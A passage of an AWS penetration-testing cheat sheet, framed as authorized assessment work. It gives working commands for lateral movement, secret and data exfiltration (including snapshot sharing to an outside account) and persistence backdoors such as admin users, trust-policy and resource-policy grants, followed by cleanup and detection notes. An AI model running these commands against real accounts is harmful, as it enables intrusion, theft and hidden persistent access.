| `IAMAuditRootUserCredentials` | Read root credential status (password, keys, MFA). Safe for evidence. |
| `IAMCreateRootUserPassword` | Re-enable a root console password (recovery then runs through the root mailbox). |
| `IAMDeleteRootUserCredentials` | Remove the root password, keys, and MFA. |
| `S3UnlockBucketPolicy` / `SQSUnlockQueuePolicy` | Delete a bucket or queue policy — including one written to keep administrators out. |

> Prove `sts:AssumeRoot` with the audit policy only. The other task policies change or remove controls and belong in the report as impact, not in the test.

---

<br>

## 6. Lateral Movement

Move between instances, roles, accounts, clusters, and private networks where permitted, using the control plane instead of the network wherever possible.

### Quick commands

```bash
aws ssm describe-instance-information --query 'InstanceInformationList[].[InstanceId,PingStatus,PlatformName,IPAddress]' --output table
aws ssm start-session --target i-0a1b2c3d4e5f6xxxx
aws ec2-instance-connect ssh --instance-id i-0a1b2c3d4e5f6xxxx --os-user ec2-user
aws ecs execute-command --cluster prod --task 1a2b3c4d5e6f4a7b8c9d0e1f2axxxxxx --container app --interactive --command "/bin/sh"
aws eks update-kubeconfig --name prod --region eu-west-1
```

```bash
aws ec2 describe-vpc-peering-connections --query 'VpcPeeringConnections[].[VpcPeeringConnectionId,RequesterVpcInfo.OwnerId,AccepterVpcInfo.OwnerId,Status.Code]' --output table
aws ec2 describe-transit-gateway-attachments --query 'TransitGatewayAttachments[].[TransitGatewayId,ResourceType,ResourceOwnerId,State]' --output table
aws ec2 describe-vpn-connections --query 'VpnConnections[].[VpnConnectionId,State,CustomerGatewayId]' --output table
aws directconnect describe-connections
aws ram get-resource-shares --resource-owner OTHER-ACCOUNTS
```

### Run commands on instances (Systems Manager)

```bash
# Requires ssm:SendCommand on the instance and the document
CMD=$(aws ssm send-command --instance-ids i-0a1b2c3d4e5f6xxxx --document-name AWS-RunShellScript \
  --parameters 'commands=["id","hostname"]' --comment "assessment 2026-06" --query Command.CommandId --output text)
aws ssm get-command-invocation --command-id "$CMD" --instance-id i-0a1b2c3d4e5f6xxxx --query '[Status,StandardOutputContent]' --output text
```

_Sample output:_

```text
Success
uid=0(root) gid=0(root) groups=0(root)
ip-10-0-1-23.eu-west-1.compute.internal
```

```bash
# Windows
aws ssm send-command --instance-ids i-0f6e5d4c3b2a1xxxx --document-name AWS-RunPowerShellScript --parameters 'commands=["whoami","hostname"]'
# Every instance carrying a tag
aws ssm send-command --targets Key=tag:Environment,Values=dev --document-name AWS-RunShellScript --parameters 'commands=["id"]'
# Interactive shell (needs the Session Manager plugin)
aws ssm start-session --target i-0a1b2c3d4e5f6xxxx
```

> Commands run as `root` / `SYSTEM`. `send-command` parameters and output are stored in the command history and may be logged to S3 or CloudWatch — keep secrets out of them.

**Pivot into the VPC through an instance** — reach databases, internal web apps, and domain controllers with no inbound rule and no VPN:

```bash
aws ssm start-session --target i-0a1b2c3d4e5f6xxxx --document-name AWS-StartPortForwardingSessionToRemoteHost \
  --parameters '{"host":["prod-db.c1a2b3xxxxxx.eu-west-1.rds.amazonaws.com"],"portNumber":["5432"],"localPortNumber":["15432"]}'
psql -h 127.0.0.1 -p 15432 -U app_user appdb
```

**On-premises servers registered in Systems Manager** (`mi-` IDs) take the same commands — a route from the cloud account into the corporate network:

```bash
aws ssm describe-instance-information --filters Key=ResourceType,Values=ManagedInstance \
  --query 'InstanceInformationList[].[InstanceId,ComputerName,IPAddress,PlatformName]' --output table
```

### EC2 Instance Connect and serial console

```bash
# Push a temporary public key (valid 60 seconds), then SSH normally
aws ec2-instance-connect send-ssh-public-key --instance-id i-0a1b2c3d4e5f6xxxx --instance-os-user ec2-user --ssh-public-key file://assess_key.pub
ssh -i assess_key ec2-user@10.0.1.23

# One step, and through an Instance Connect Endpoint for instances with no public IP
aws ec2-instance-connect ssh --instance-id i-0a1b2c3d4e5f6xxxx --os-user ec2-user --connection-type eice
aws ec2 describe-instance-connect-endpoints --query 'InstanceConnectEndpoints[].[InstanceConnectEndpointId,VpcId,SubnetId,State]' --output table

# Raw TCP tunnel to any port on a private instance (RDP, databases)
aws ec2-instance-connect open-tunnel --instance-id i-0f6e5d4c3b2a1xxxx --remote-port 3389 --local-port 13389

# Serial console: works even when the network path is closed
aws ec2-instance-connect send-serial-console-ssh-public-key --instance-id i-0a1b2c3d4e5f6xxxx --serial-port 0 --ssh-public-key file://assess_key.pub
ssh -i assess_key i-0a1b2c3d4e5f6xxxx.port0@serial-console.ec2-instance-connect.eu-west-1.aws
```

### Pivot via instance or task role (resource → cloud identity)

After landing on an instance, task, pod, or function, collect its role credentials (section 3) and start enumeration again as that identity. Workload roles are frequently broader than the user you started with, and many are trusted by roles in other accounts.

### Role chaining and cross-account movement

```bash
# Roles in this account that outside accounts may assume
aws iam list-roles --output text --query \
  'Roles[?contains(to_string(AssumeRolePolicyDocument.Statement[].Principal),`arn:aws:iam::`)].[RoleName,to_string(AssumeRolePolicyDocument.Statement[].Principal.AWS)]'

# Roles elsewhere that this principal has used (the outbound direction)
aws cloudtrail lookup-events --lookup-attributes AttributeKey=EventName,AttributeValue=AssumeRole --max-items 200 \
  --query 'Events[].CloudTrailEvent' --output text | jq -r '.requestParameters.roleArn? // empty' | sort | uniq -c | sort -nr

# Try one role name across every account in the organization
for a in $(aws organizations list-accounts --query 'Accounts[?Status==`ACTIVE`].Id' --output text); do
  aws sts assume-role --role-arn "arn:aws:iam::$a:role/OrganizationAccountAccessRole" --role-session-name assess \
    --query Credentials.AccessKeyId --output text >/dev/null 2>&1 && echo "[+] $a"
done
```

_Sample output:_

```text
[+] 444455556666
[+] 123456789012
```

```bash
cloudfox aws --profile target role-trusts
cloudfox aws --profile target outbound-assumed-roles
pacu --session target --module-name organizations__assume_role --exec
```

> Role names that exist in every account by design: `OrganizationAccountAccessRole`, `AWSControlTowerExecution`, `AWSCloudFormationStackSetExecutionRole`, and the `AWSReservedSSO_*` roles created by Identity Center. A trust policy naming `arn:aws:iam::<account>:root` trusts every principal in that account that has `sts:AssumeRole`.

### Kubernetes (EKS)

```bash
aws eks update-kubeconfig --name prod --region eu-west-1
kubectl auth can-i --list
kubectl get secrets --all-namespaces
kubectl get pods --all-namespaces -o custom-columns='NS:.metadata.namespace,POD:.metadata.name,SA:.spec.serviceAccountName,NODE:.spec.nodeName,HOSTNET:.spec.hostNetwork'
kubectl get serviceaccounts --all-namespaces -o json | jq -r '.items[] | select(.metadata.annotations["eks.amazonaws.com/role-arn"]) | [.metadata.namespace,.metadata.name,.metadata.annotations["eks.amazonaws.com/role-arn"]] | @tsv'
aws eks list-pod-identity-associations --cluster-name prod
```

_Sample output of the service-account query:_

```text
kube-system   aws-load-balancer-controller   arn:aws:iam::123456789012:role/eks-prod-alb-controller
payments      payments-api                   arn:aws:iam::123456789012:role/eks-prod-payments
ci            deployer                       arn:aws:iam::123456789012:role/eks-prod-admin-deployer
```

> Any pod you can create or exec into under one of those service accounts gets the mapped IAM role. Pod → node role (IMDS) → other pods' secrets → their IAM roles is the usual chain.

### Containers (ECS)

```bash
aws ecs list-tasks --cluster prod --query taskArns --output text
aws ecs describe-tasks --cluster prod --tasks 1a2b3c4d5e6f4a7b8c9d0e1f2axxxxxx --query 'tasks[].[taskDefinitionArn,enableExecuteCommand,launchType]' --output text
aws ecs execute-command --cluster prod --task 1a2b3c4d5e6f4a7b8c9d0e1f2axxxxxx --container app --interactive --command "/bin/sh"
```

### Databases through the control plane

```bash
# IAM database authentication: a 15-minute password minted from your role
aws rds generate-db-auth-token --hostname prod-db.c1a2b3xxxxxx.eu-west-1.rds.amazonaws.com --port 5432 --username iam_admin --region eu-west-1
# Aurora Data API: SQL over HTTPS, no network path needed
aws rds-data execute-statement --resource-arn arn:aws:rds:eu-west-1:123456789012:cluster:prod-aurora \
  --secret-arn arn:aws:secretsmanager:eu-west-1:123456789012:secret:prod/db/master-AbCdEf --database appdb --sql "select current_user"
# Redshift temporary database credentials
aws redshift get-cluster-credentials --cluster-identifier analytics --db-user admin --db-name dev
```

### Hybrid / on-prem reach

Inspect Site-to-Site VPN and Direct Connect links, Transit Gateway attachments owned by other accounts, hybrid `mi-` managed instances, AWS Managed Microsoft AD / AD Connector (`aws ds describe-directories`), and IAM Roles Anywhere trust anchors (`aws rolesanywhere list-trust-anchors`) to find routes between the cloud accounts and the corporate network.

### Graph-based analysis with PMapper and CloudFox

Collect IAM once, then ask who can reach what — the AWS counterpart of a BloodHound collection.

```bash
pmapper --profile target graph create
pmapper --profile target query 'who can do iam:PassRole with *'
pmapper --profile target query 'preset privesc *'
pmapper --profile target visualize --filetype svg

cloudfox aws --profile target pmapper          # reads the PMapper graph: who can reach admin
cloudfox aws --profile target workloads        # compute with a role that is admin, or can become admin
cloudfox aws --profile target resource-trusts  # resource policies that trust other accounts or everyone
```

_Sample output of `preset privesc`:_

```text
user/dev-anna can escalate privileges by accessing the administrative principal role/LambdaAdminRole:
   user/dev-anna can use Lambda to create a new function with arbitrary code, then pass and access role/LambdaAdminRole
role/AppServerRole can escalate privileges by accessing the administrative principal role/CloudFormationDeployRole:
   role/AppServerRole can create a stack in CloudFormation and pass role/CloudFormationDeployRole
```

> Log the operator identity, source IP, account, and output file names for cleanup and reporting.

---

<br>

## 7. Data Exfiltration

Collect only in-scope evidence from reachable buckets, secrets, snapshots, databases, images, and logs for validation and reporting.

### Quick commands

```bash
aws s3 ls s3://target-backups --recursive --human-readable --summarize
aws s3 cp s3://target-backups/backups/db-2026-06-01.sql.gz ./loot/
aws s3 sync s3://target-backups ./loot/target-backups --exclude "*" --include "*.sql*" --include "*.env" --include "*.pem"
aws secretsmanager get-secret-value --secret-id prod/db/master --query SecretString --output text
aws ssm get-parameters-by-path --path /prod --recursive --with-decryption
aws dynamodb scan --table-name Customers --max-items 25
```

### S3 objects

```bash
aws s3 cp s3://target-backups/backups/db-2026-06-01.sql.gz ./loot/
aws s3 sync s3://target-backups ./loot/target-backups --exclude "*" --include "*.sql*" --include "*.env" --include "*.pem"
aws s3 presign s3://target-backups/backups/db-2026-06-01.sql.gz --expires-in 3600     # hand-off link for evidence
```

_Sample output of `aws s3 cp`:_

```text
download: s3://target-backups/backups/db-2026-06-01.sql.gz to loot/db-2026-06-01.sql.gz
```

> Look at size before syncing (`--summarize`, or `--dryrun` on the sync). A sample that proves access is evidence; a full copy of a production bucket is a data-handling problem for you and the client.

### S3 object versions

Versioning keeps overwritten and "deleted" objects. List versions first, then fetch the exact one needed for evidence.

```bash
aws s3api list-object-versions --bucket target-backups --prefix config/ --output table \
  --query 'Versions[].{Key:Key,VersionId:VersionId,Latest:IsLatest,Modified:LastModified,Size:Size}'
```

_Sample output:_

```text
--------------------------------------------------------------------------------------------------------
|                                          ListObjectVersions                                          |
+--------------+---------+----------------------------+--------+---------------------------------------+
|      Key     | Latest  |         Modified           | Size   |               VersionId               |
+--------------+---------+----------------------------+--------+---------------------------------------+
|  config/.env |  True   |  2026-06-01T02:14:09+00:00 |  412   |  Yk3nB8sVq1cXroDTDmJ.rYWIsF1XEXAMPLE  |
|  config/.env |  False  |  2026-05-18T09:30:11+00:00 |  2048  |  3HL4kqtJlcpXroDTDmJ.rYWIsF0XEXAMPLE  |
+--------------+---------+----------------------------+--------+---------------------------------------+
```

```bash
aws s3api get-object --bucket target-backups --key config/.env --version-id "3HL4kqtJlcpXroDTDmJ.rYWIsF0XEXAMPLE" ./loot/env.previous
# Objects that were "deleted" (a delete marker hides them; the data is still there)
aws s3api list-object-versions --bucket target-backups --query 'DeleteMarkers[?IsLatest==`true`].[Key,VersionId]' --output text
```

### Secrets Manager and Parameter Store

```bash
aws secretsmanager get-secret-value --secret-id prod/db/master --query SecretString --output text | jq .
aws secretsmanager list-secret-version-ids --secret-id prod/db/master --include-deprecated
aws secretsmanager get-secret-value --secret-id prod/db/master --version-stage AWSPREVIOUS --query SecretString --output text
aws secretsmanager get-secret-value --secret-id prod/db/master --version-id 1a2b3c4d-5e6f-4a7b-8c9d-0e1f2axxxxxx --query SecretString --output text
aws secretsmanager batch-get-secret-value --filters Key=name,Values=prod/ --query 'SecretValues[].[Name,SecretString]' --output text

aws ssm get-parameters-by-path --path / --recursive --with-decryption --query 'Parameters[].[Name,Value]' --output text
aws ssm get-parameter-history --name /prod/app/db_password --with-decryption --query 'Parameters[].[Version,LastModifiedDate,Value]' --output text
```

_Sample output of `get-secret-value`:_

```text
{
  "username": "postgres",
  "password": "S4mple-Db-Master-Redacted!",
  "host": "prod-db.c1a2b3xxxxxx.eu-west-1.rds.amazonaws.com",
  "port": 5432,
  "dbname": "appdb"
}
```

> Previous versions and parameter history regularly hold credentials that were "rotated" in the secret but never changed on the system they unlock.

### EBS volumes and snapshots

Disk images give you everything on the host: application config, SSH keys, shadow files, and `NTDS.dit` from a domain controller.

```bash
aws ec2 describe-volumes --query 'Volumes[].[VolumeId,Size,Encrypted,Attachments[0].InstanceId]' --output table
aws ec2 describe-snapshots --owner-ids self --query 'Snapshots[].[SnapshotId,VolumeId,VolumeSize,Encrypted,StartTime]' --output table

# Download an existing snapshot block by block (ebs:ListSnapshotBlocks + ebs:GetSnapshotBlock) — nothing is shared or created
dsnap --profile target --region eu-west-1 get snap-0a1b2c3d4e5f6xxxx
coldsnap download snap-0a1b2c3d4e5f6xxxx disk.img

# ⚠️ No snapshot yet: create one, and share it with your account only if a direct download is not possible
aws ec2 create-snapshot --volume-id vol-0a1b2c3d4e5f6xxxx --description "assessment 2026-06" \
  --tag-specifications 'ResourceType=snapshot,Tags=[{Key=Name,Value=assessment-2026-06}]'
aws ec2 modify-snapshot-attribute --snapshot-id snap-0a1b2c3d4e5f6xxxx --attribute createVolumePermission --operation-type add --user-ids 999988887777
```

```bash
# Mount the downloaded image read-only
sudo losetup -fP --show disk.img && sudo mount -o ro /dev/loop0p1 /mnt/snap
```

> Snapshots encrypted with the default `aws/ebs` key cannot be shared across accounts; ones under a customer-managed key need access to that key as well. The direct-download route avoids both, and avoids leaving a cross-account share behind.

### RDS data

```bash
aws rds describe-db-snapshots --query 'DBSnapshots[].[DBSnapshotIdentifier,DBInstanceIdentifier,Encrypted,SnapshotCreateTime]' --output table

# ⚠️ Restore a copy next to the original, set your own master password on the copy, query it, delete it
aws rds restore-db-instance-from-db-snapshot --db-instance-identifier assessment-restore --db-snapshot-identifier rds:prod-db-2026-06-17-02-10 \
  --db-instance-class db.t3.medium --no-publicly-accessible --tags Key=Name,Value=assessment-2026-06
aws rds modify-db-instance --db-instance-identifier assessment-restore --master-user-password 'Assess-2026!xRestore' --apply-immediately
aws rds delete-db-instance --db-instance-identifier assessment-restore --skip-final-snapshot

# ⚠️ Or share a manual snapshot with your account
aws rds modify-db-snapshot-attribute --db-snapshot-identifier prod-db-manual --attribute-name restore --values-to-add 999988887777
```

> Never reset the master password on the production instance itself — it breaks the application. The restored copy costs money while it runs: delete it the same day.

### DynamoDB

```bash
aws dynamodb describe-table --table-name Customers --query 'Table.[ItemCount,TableSizeBytes]'
aws dynamodb scan --table-name Customers --max-items 25
aws dynamodb scan --table-name Customers --select COUNT
```

_Sample output of the first `scan` (trimmed):_

```text
{
    "Items": [
        {
            "customer_id": { "S": "c-000184" },
            "email": { "S": "j.doe@example.com" },
            "iban": { "S": "ABC17 0020 0128 0000 0012 0052 xxxx" }
        }
    ],
    "Count": 25,
    "ScannedCount": 25,
    "NextToken": "eyJFeGNsdXNpdmVTdGFydEtleSI6...TRUNCATED..."
}
```

> A full scan of a large table consumes its read capacity and can throttle the application. Sample with `--max-items`.

### Container images and function code

```bash
aws ecr get-login-password --region eu-west-1 | docker login --username AWS --password-stdin 123456789012.dkr.ecr.eu-west-1.amazonaws.com
docker pull 123456789012.dkr.ecr.eu-west-1.amazonaws.com/app:latest
docker history --no-trunc 123456789012.dkr.ecr.eu-west-1.amazonaws.com/app:latest | grep -iE "secret|password|token|key"
trufflehog docker --image 123456789012.dkr.ecr.eu-west-1.amazonaws.com/app:latest --results=verified,unknown

aws lambda get-function --function-name billing-export --query Code.Location --output text | xargs curl -so billing-export.zip
aws lambda list-layers --query 'Layers[].[LayerName,LatestMatchingVersion.LayerVersionArn]' --output text
aws lambda get-layer-version-by-arn --arn arn:aws:lambda:eu-west-1:123456789012:layer:shared-libs:7 --query Content.Location --output text | xargs curl -so layer.zip
```

### CloudWatch Logs

```bash
aws logs describe-log-groups --query 'logGroups[].[logGroupName,storedBytes,retentionInDays]' --output table
aws logs filter-log-events --log-group-name /aws/lambda/billing-export --filter-pattern '?password ?secret ?token ?AKIA ?Authorization' \
  --max-items 50 --query 'events[].message' --output text
aws logs tail /aws/lambda/billing-export --since 1d
```

_Sample output of `filter-log-events`:_

```text
2026-06-16T22:01:14.512Z  INFO  connecting with postgres://app_user:S4mple-Db-Pass-Redacted!@prod-db.c1a2b3xxxxxx.eu-west-1.rds.amazonaws.com/appdb
2026-06-16T22:01:15.004Z  DEBUG upstream headers {"Authorization":"Bearer eyJhbGciOi...TRUNCATED..."}
```

### Bedrock prompts and knowledge bases

```bash
aws bedrock get-model-invocation-logging-configuration --query 'loggingConfig.[s3Config.bucketName,cloudWatchConfig.logGroupName]' --output text
aws bedrock-agent list-data-sources --knowledge-base-id KB1A2B3CXX --query 'dataSourceSummaries[].[name,dataSourceId]' --output text
aws bedrock-agent get-data-source --knowledge-base-id KB1A2B3CXX --data-source-id DS1A2B3CXX --query dataSource.dataSourceConfiguration
```

> Invocation logs hold full prompts and model responses — users paste credentials, customer records, and source code into chat. Knowledge-base data sources point at the buckets and document stores the model was fed from.

---

<br>

## 8. Persistence & Backdoors

Assess persistence mechanisms such as access keys, role trusts, federation, resource policies, and Kubernetes access; document and remove every artifact.

### Quick commands

```bash
aws iam list-users --query 'Users[].[UserName,CreateDate]' --output table
aws iam list-access-keys --user-name svc-deploy --query 'AccessKeyMetadata[].[AccessKeyId,Status,CreateDate]' --output table
aws iam get-access-key-last-used --access-key-id AKIAIOSFODNN7EXAMPLE
aws iam list-roles --query 'Roles[].[RoleName,CreateDate,to_string(AssumeRolePolicyDocument.Statement[].Principal)]' --output text
aws iam list-open-id-connect-providers && aws iam list-saml-providers
aws rolesanywhere list-trust-anchors && aws rolesanywhere list-profiles
```

```bash
# Everything your own session did (use it to build the cleanup list)
aws cloudtrail lookup-events --lookup-attributes AttributeKey=Username,AttributeValue=assess --max-items 200 \
  --query 'Events[].[EventTime,EventSource,EventName]' --output table
```

### ⚠️ IAM user with a high-privilege policy

```bash
aws iam create-user --user-name svc-backup-sync --tags Key=Purpose,Value=assessment-2026-06
aws iam attach-user-policy --user-name svc-backup-sync --policy-arn arn:aws:iam::aws:policy/AdministratorAccess
aws iam create-access-key --user-name svc-backup-sync
```

_Sample output of `create-user`:_

```text
{
    "User": {
        "UserName": "svc-backup-sync",
        "UserId": "AIDAIOSFODNN7EXAMPLE",
        "Arn": "arn:aws:iam::123456789012:user/svc-backup-sync",
        "CreateDate": "2026-06-17T10:02:11+00:00"
    }
}
```

### ⚠️ Second access key or console password on an existing user

```bash
aws iam create-access-key --user-name svc-deploy
aws iam create-login-profile --user-name svc-deploy --password 'Assess-2026!x' --no-password-reset-required
```

> Quieter than a new user: nothing new appears in the user list, and the service account's normal activity hides yours.

### ⚠️ Role trust backdoor (cross-account)

Add your own account to the trust policy of an existing privileged role. Access then needs no credential stored in the target account at all.

```bash
aws iam get-role --role-name OrganizationAccountAccessRole --query Role.AssumeRolePolicyDocument > trust-original.json
jq '.Statement += [{"Effect":"Allow","Principal":{"AWS":"arn:aws:iam::999988887777:root"},"Action":"sts:AssumeRole"}]' trust-original.json > trust-new.json
aws iam update-assume-role-policy --role-name OrganizationAccountAccessRole --policy-document file://trust-new.json

# Later, from your own account
aws sts assume-role --role-arn arn:aws:iam::123456789012:role/OrganizationAccountAccessRole --role-session-name assess --profile assessor
```

### Sessions that outlive the key (`GetFederationToken`)

```bash
aws sts get-federation-token --name assess --duration-seconds 129600 --policy-arns arn=arn:aws:iam::aws:policy/AdministratorAccess
```

> Called with an IAM user's long-term key, this returns a session valid for up to 36 hours that **stays valid when the access key is deleted or deactivated**. Responders have to attach an explicit deny to the user (or delete the user) to end it. The session cannot call IAM or most STS APIs directly, but it can be exchanged for a console session (section 3).

### ⚠️ Resource-based policy backdoors

Access granted on the resource does not show up in any IAM user or role listing.

```bash
# Lambda: let your account invoke a privileged function
aws lambda add-permission --function-name billing-export --statement-id assess-2026-06 --action lambda:InvokeFunction --principal 999988887777
# KMS: a grant instead of a key-policy change
aws kms create-grant --key-id 1a2b3c4d-5e6f-4a7b-8c9d-0e1f2axxxxxx --grantee-principal arn:aws:iam::999988887777:root --operations Decrypt GenerateDataKey
# Secrets Manager, S3, ECR: resource policy naming your account
aws secretsmanager put-resource-policy --secret-id prod/db/master --resource-policy file://secret-policy.json
aws s3api put-bucket-policy --bucket target-backups --policy file://bucket-policy.json
aws ecr set-repository-policy --repository-name app --policy-text file://repo-policy.json
```

> `put-bucket-policy`, `put-resource-policy`, and `set-repository-policy` replace the existing policy. Read it first, append your statement, and keep the original for the restore.

### ⚠️ Additional federation and trust anchors

```bash
# IAM Roles Anywhere: your own CA becomes a credential source for a role
aws rolesanywhere create-trust-anchor --name assess-anchor --enabled --source file://trust-anchor-source.json
aws rolesanywhere create-profile --name assess-profile --enabled --role-arns arn:aws:iam::123456789012:role/AppServerRole
aws_signing_helper credential-process --certificate client.pem --private-key client.key \
  --trust-anchor-arn arn:aws:rolesanywhere:eu-west-1:123456789012:trust-anchor/1a2b3c4d-5e6f-4a7b-8c9d-0e1f2axxxxxx \
  --profile-arn arn:aws:rolesanywhere:eu-west-1:123456789012:profile/9f8e7d6c-5b4a-4c3d-9e8f-7a6b5cxxxxxx \
  --role-arn arn:aws:iam::123456789012:role/AppServerRole

# A second identity provider that a role trusts
aws iam create-open-id-connect-provider --url https://oidc.assessor.example --client-id-list sts.amazonaws.com
```

> The role's trust policy must also allow `rolesanywhere.amazonaws.com` (or the new provider). Review existing anchors, SAML providers, and OIDC providers in every assessment: one unknown entry is a standing door into the account.

### ⚠️ Kubernetes and workload persistence

```bash
# EKS access entry for an identity you control (section 5) survives kubeconfig and RBAC clean-ups
aws eks list-access-entries --cluster-name prod
# Lambda: a public function URL on an existing function
aws lambda create-function-url-config --function-name billing-export --auth-type NONE
# EventBridge rules and schedules that re-create access
aws events list-rules --query 'Rules[].[Name,State,ScheduleExpression,EventPattern]' --output text
```

### Cleanup checklist

- Delete created users, access keys, login profiles, policies and policy versions, functions, stacks, instances, snapshots, and restored databases.
- Restore every trust policy, bucket policy, resource policy, and function you changed from the saved original.
- Remove access entries, grants (`aws kms retire-grant` / `revoke-grant`), shares, and Lambda permissions (`aws lambda remove-permission`).
- Confirm with `aws cloudtrail lookup-events` filtered on your session name, and hand the list to the client.

---

## Tooling Reference

| Tool | Use | Source |
|---|---|---|
| **AWS CLI v2** | Native CLI for every AWS API; `aws login`, SSO, Instance Connect, and Session Manager helpers | [aws/aws-cli](https://github.com/aws/aws-cli) |
| **Session Manager plugin** | Required by `aws ssm start-session` and `aws ecs execute-command` | [aws/session-manager-plugin](https://github.com/aws/session-manager-plugin) |
| **Pacu** | AWS exploitation framework: enumeration, privilege-escalation scan, persistence modules | [RhinoSecurityLabs/pacu](https://github.com/RhinoSecurityLabs/pacu) |
| **CloudFox** | Situational awareness: inventory, endpoints, env vars, role trusts, workloads | [BishopFox/cloudfox](https://github.com/BishopFox/cloudfox) |
| **PMapper** | IAM graph and privilege-escalation path queries | [nccgroup/PMapper](https://github.com/nccgroup/PMapper) |
| **pathfinding.cloud** | Catalogue of IAM privilege-escalation paths with prerequisites and detections | [DataDog/pathfinding.cloud](https://github.com/DataDog/pathfinding.cloud) |
| **Pathrunner** | Exploitation framework for the pathfinding.cloud paths | [DataDog/pathrunner](https://github.com/DataDog/pathrunner) |
| **CloudPEASS (AWSPEAS)** | Read-only permission discovery for the current principal with escalation hints | [carlospolop/CloudPEASS](https://github.com/carlospolop/CloudPEASS) |
| **enumerate-iam** | Brute-force which read APIs a key may call | [andresriancho/enumerate-iam](https://github.com/andresriancho/enumerate-iam) |
| **Cloudsplaining** | Risk report over `get-account-authorization-details` output | [salesforce/cloudsplaining](https://github.com/salesforce/cloudsplaining) |
| **IAMActionHunter** | Query collected IAM policies for specific actions | [RhinoSecurityLabs/IAMActionHunter](https://github.com/RhinoSecurityLabs/IAMActionHunter) |
| **Quiet Riot** | Unauthenticated enumeration of accounts, users, roles, and root e-mails | [righteousgambit/quiet-riot](https://github.com/righteousgambit/quiet-riot) |
| **s3-account-search** | Recover the account ID behind a bucket | [WeAreCloudar/s3-account-search](https://github.com/WeAreCloudar/s3-account-search) |
| **S3Scanner** | Find and permission-check buckets | [sa7mon/S3Scanner](https://github.com/sa7mon/S3Scanner) |
| **cloud_enum** | Public cloud asset enumeration across AWS, Azure, and GCP naming patterns | [initstring/cloud_enum](https://github.com/initstring/cloud_enum) |
| **TruffleHog** | Secret scanning for Git, S3, container images, and file systems | [trufflesecurity/trufflehog](https://github.com/trufflesecurity/trufflehog) |
| **GoAWSConsoleSpray** | IAM user console password spraying | [WhiteOakSecurity/GoAWSConsoleSpray](https://github.com/WhiteOakSecurity/GoAWSConsoleSpray) |
| **dsnap** | Download EBS snapshots through the EBS direct APIs | [RhinoSecurityLabs/dsnap](https://github.com/RhinoSecurityLabs/dsnap) |
| **coldsnap** | Upload and download EBS snapshots (AWS Labs) | [awslabs/coldsnap](https://github.com/awslabs/coldsnap) |
| **aws_consoler** | Turn CLI credentials into a console session | [NetSPI/aws_consoler](https://github.com/NetSPI/aws_consoler) |
| **IAM Roles Anywhere credential helper** | `aws_signing_helper` for certificate-based role sessions | [aws/rolesanywhere-credential-helper](https://github.com/aws/rolesanywhere-credential-helper) |
| **Prowler** | Configuration and compliance auditing | [prowler-cloud/prowler](https://github.com/prowler-cloud/prowler) |
| **ScoutSuite** | Multi-cloud configuration auditing | [nccgroup/ScoutSuite](https://github.com/nccgroup/ScoutSuite) |
| **Cartography** | Graph of assets and relationships across accounts | [cartography-cncf/cartography](https://github.com/cartography-cncf/cartography) |
| **Stratus Red Team** | Detonate individual attack techniques to test detections | [DataDog/stratus-red-team](https://github.com/DataDog/stratus-red-team) |
| **Peirates** | Kubernetes post-exploitation, including cloud credential theft from pods | [inguardians/peirates](https://github.com/inguardians/peirates) |
| **kubectl** | Kubernetes cluster and pod interaction during EKS assessments | [kubernetes/kubectl](https://github.com/kubernetes/kubectl) |
| **CloudGoat / IAM Vulnerable / Pathfinding Labs** | Deliberately vulnerable AWS labs for practice | [RhinoSecurityLabs/cloudgoat](https://github.com/RhinoSecurityLabs/cloudgoat) · [BishopFox/iam-vulnerable](https://github.com/BishopFox/iam-vulnerable) · [DataDog/pathfinding-labs](https://github.com/DataDog/pathfinding-labs) |

---

## Defensive / Detection Notes

The same actions leave these signals — useful for the report's blue-team section:

- **CloudTrail management events** record every control-plane action above. High-value alerts: `CreateAccessKey`, `CreateLoginProfile` / `UpdateLoginProfile`, `AttachUserPolicy` / `PutUserPolicy`, `CreatePolicyVersion`, `UpdateAssumeRolePolicy`, `CreateUser`, `GetFederationToken`, `AssumeRoot`, and `PassRole`-bearing calls (`RunInstances`, `CreateFunction`, `CreateStack`) from principals that never made them before.
- **Enumeration** shows up as a burst of `AccessDenied` errors across many services, `GetAccountAuthorizationDetails`, `GenerateCredentialReport`, and `ListSecrets` followed by many `GetSecretValue` or a recursive `GetParametersByPath` with decryption.
- **GuardDuty** raises `UnauthorizedAccess:IAMUser/InstanceCredentialExfiltration.OutsideAWS` / `.InsideAWS` when instance credentials are used elsewhere, `PenTest:IAMUser/KaliLinux` (also Parrot and Pentoo) from the SDK user agent of those distributions, and the `AnomalousBehavior` family for unusual discovery, persistence, and privilege-escalation calls. Expect these on an assumed-breach test and agree beforehand whether they should fire.
- **Data events are off by default.** Without S3, Lambda, and DynamoDB data events on the trail, object reads, function invocations, and table scans leave no record — report the gap wherever section 7 succeeded unnoticed.
- **Sign-in signals:** `ConsoleLogin` failures (spraying), `sso-oidc:CreateToken` with the device-code grant, and `AuthorizeOAuth2Access` / `CreateOAuth2Token` for `aws login` cross-device sessions from an unexpected IP.
- **Compute access:** `SendCommand`, `StartSession`, `SendSSHPublicKey`, `ExecuteCommand`, `ModifyInstanceAttribute` on user data, and EKS `CreateAccessEntry` / `AssociateAccessPolicy` granting cluster-admin policies.
- **Sharing and exposure:** `ModifySnapshotAttribute`, `ModifyDBSnapshotAttribute`, `PutBucketPolicy`, `AddPermission`, `CreateGrant`, and `CreateFunctionUrlConfig` with `AuthType NONE`; IAM Access Analyzer flags the resulting external access.
- **Hardening that closes most of this sheet:** enforce IMDSv2 with hop limit 1; no long-lived access keys (Identity Center, roles, OIDC with a pinned `sub`); permissions boundaries and SCPs / RCPs that deny IAM self-modification and restrict `iam:PassRole`; account-level S3 Block Public Access; block public snapshot and AMI sharing and enable Allowed AMIs; `sts:ExternalId` on third-party roles; organization-wide CloudTrail with data events on sensitive buckets; an SCP denying the device-code and cross-device sign-in flows where they are not needed.

---

## References

### Guides and methodology
- CloudBreach - Breaching AWS: https://cloudbreach.io/courses/breaching-aws
- HackTricks Cloud — AWS pentesting: https://cloud.hacktricks.wiki/en/pentesting-cloud/aws-security/index.html
- Rhino Security Labs — AWS privilege escalation methods: https://rhinosecuritylabs.com/aws/aws-privilege-escalation-methods-mitigation/
- MITRE ATT&CK — IaaS matrix: https://attack.mitre.org/matrices/enterprise/cloud/iaas/
- AWS — Threat Technique Catalog: https://aws-samples.github.io/threat-technique-catalog-for-aws/
- Stratus Red Team — AWS attack techniques: https://stratus-red-team.cloud/attack-techniques/AWS/
- AWS — Penetration testing policy: https://aws.amazon.com/security/penetration-testing/

### Research behind specific techniques
